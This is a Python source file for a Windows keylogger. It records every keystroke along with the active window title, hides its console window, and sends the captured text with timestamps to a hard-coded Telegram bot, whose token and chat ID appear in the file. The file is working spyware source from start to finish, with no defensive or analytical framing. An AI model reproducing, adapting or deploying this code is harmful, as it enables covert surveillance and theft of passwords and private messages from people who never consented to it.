import pynput
import requests
import threading
import time
import os
from datetime import datetime
import win32gui
import win32process
import psutil  # ADD THIS LINE
import win32con
import win32api
import ctypes
from ctypes import wintypes

# TELEGRAM CONFIG
BOT_TOKEN = "8360851795:AAHLCzgEaXGqc46zlMGBIxcmet3jUxqsroU"
CHAT_ID = "5354211098"
TELEGRAM_URL = f"https://api.telegram.org/bot8360851795:AAHLCzgEaXGqc46zlMGBIxcmet3jUxqsroU/sendMessage"

class AdvancedKeylogger:
    def __init__(self):
        self.buffer = ""
        self.word_buffer = []
        self.running = True
        self.last_window = ""
        self.hwnd = None
        self.send_queue = []  #  FAST TYPING 
        self.sending = False  #  PREVENT LAG
        
    def get_active_window(self):
        """Get EXACT format: [filename] window_title"""
        try:
            hwnd = win32gui.GetForegroundWindow()
            window_title = win32gui.GetWindowText(hwnd)
            
            if not window_title or window_title == "":
                return "[Desktop]"
                
            # Get process name for the active window 
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            try:
                process = psutil.Process(pid)
                exe_name = process.name().replace('.exe', '.py' if 'python' in process.name().lower() else '')
            except:
                exe_name = "Unknown"
            
            # PERFECT FORMAT MATCH
            if "code" in window_title.lower() and "visual studio" in window_title.lower():
                exe_name = "keylogger.py"
            
            window_display = f"[{exe_name}] {window_title[:60]}"
            return window_display
            
        except:
            return "[System]"
    
    def on_press(self, key):
        if not self.running:
            return False
            
        # ESC = STOP KEY
        if key == pynput.keyboard.Key.esc:
            self.stop_keylogger()
            return False
            
        try:
            char = key.char
            if char:  # Printable character
                self.buffer += char
        except AttributeError:
            # Space/Enter = end of word
            if key in (pynput.keyboard.Key.space, pynput.keyboard.Key.enter):
                if self.buffer.strip():
                    self.send_queue.append(self.buffer.strip())  #  FAST QUEUE
                    self.buffer = ""
                    
                    #  NON-BLOCKING SEND (fast typing fix)
                    if not self.sending:
                        self.sending = True
                        threading.Thread(target=self.send_words_threaded, daemon=True).start()
    
    def send_words_threaded(self):  #  NEW FAST THREAD
        """Fast non-blocking send"""
        while self.send_queue:
            word = self.send_queue.pop(0)
            self.send_single_word(word)
            time.sleep(0.01)  #  Tiny delay prevents spam
        self.sending = False
    
    def send_single_word(self, word):  #  SPLIT FROM send_words
        try:
            hostname = os.getenv('COMPUTERNAME', 'SAMARTH')  # Your hostname
            active_win = self.get_active_window()
            
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")  # FULL DATE TIME
            
            # EXACT FORMAT YOU WANT
            message = f"""[{active_win}]
{timestamp} : {word}"""
            
            payload = {
                'chat_id': CHAT_ID,
                'text': message,
                'parse_mode': 'Markdown',
                'disable_web_page_preview': True
            }
            
            requests.post(TELEGRAM_URL, json=payload, timeout=8)
            
        except:
            pass
    
    def send_words(self):  #  KEPT FOR TIMER COMPATIBILITY
        """Legacy call for timer"""
        pass
    
    def timer_sender(self):
        """Send remaining words every 30s"""
        while self.running:
            time.sleep(30)
            if self.buffer.strip():  # Send unfinished buffer
                current_win = self.get_active_window()
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                word = self.buffer.strip()
                message = f"""[{current_win}]
{timestamp} : {word}"""
                try:
                    requests.post(TELEGRAM_URL, json={
                        'chat_id': CHAT_ID,
                        'text': message,
                        'parse_mode': 'Markdown'
                    }, timeout=5)
                except:
                    pass
                self.buffer = ""
    
    def send_window_change(self, window):
        """Notify window switches - DISABLED for clean output"""
        pass
    
    def stop_keylogger(self):
        """ESC handler"""
        self.running = False
        hostname = os.getenv('COMPUTERNAME', 'SAMARTH')
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            requests.post(TELEGRAM_URL, json={
                'chat_id': CHAT_ID,
                'text': f"[STOPPED]\n{timestamp} : Keylogger stopped (ESC)",
                'parse_mode': 'Markdown'
            })
        except:
            pass
        print("Keylogger stopped by ESC")
    
    def hide_console(self):
        """True background mode"""
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), win32con.SW_HIDE)
    
    def start(self):
        self.hide_console()
        
        # Timer thread only
        timer_thread = threading.Thread(target=self.timer_sender, daemon=True)
        timer_thread.start()
        
        # Key listener
        with pynput.keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()

if __name__ == "__main__":
    AdvancedKeylogger().start()